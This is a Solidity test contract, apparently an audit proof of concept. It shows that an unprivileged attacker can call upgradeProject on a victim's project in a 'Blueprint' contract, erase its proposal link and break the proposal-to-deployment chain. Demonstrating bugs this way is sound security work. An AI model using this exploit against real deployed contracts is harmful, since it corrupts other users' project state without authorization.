// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_283_L02_r1 is ExhibitHarness {
    function _setupProject(address user, bytes32 pid) private {
        vm.prank(user);
        blueprint.createProjectIDAndProposalRequest(pid, "param", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_none", 1);

        address victim = makeAddr("victim");
        address attacker = makeAddr("attacker");
        _attacker(attacker);
        _victim(victim);

        bytes32 pid1 = keccak256("project1");
        bytes32 pid2 = keccak256("project2");

        // Probe before: victim's normal proposal+deployment flow works and links proposal
        _setupProject(victim, pid1);
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid1, "proposal", "https://server");
        (, bytes32 propId1, ) = blueprint.getProjectInfo(pid1);
        assertTrue(propId1 != 0, "probe: proposal link missing before attack");

        // Victim sets up second project with a proposal
        _setupProject(victim, pid2);
        (, bytes32 propId2, ) = blueprint.getProjectInfo(pid2);
        assertTrue(propId2 != 0, "proposal not recorded");

        // Attacker resets the project state without any authorization
        bytes memory data = abi.encodeCall(BlueprintCore.upgradeProject, (pid2));
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject reverted for unprivileged caller");

        // Proposal link wiped by attacker
        (, bytes32 propAfter, ) = blueprint.getProjectInfo(pid2);
        assertTrue(propAfter == 0, "proposal requestID not reset");

        // Victim continues: creates deployment request; proposal-to-deployment chain broken
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal2", "https://server");
        (, bytes32 propFinal, ) = blueprint.getProjectInfo(pid2);
        assertTrue(propFinal == 0, "proposal link survived: no impact");
    }
}
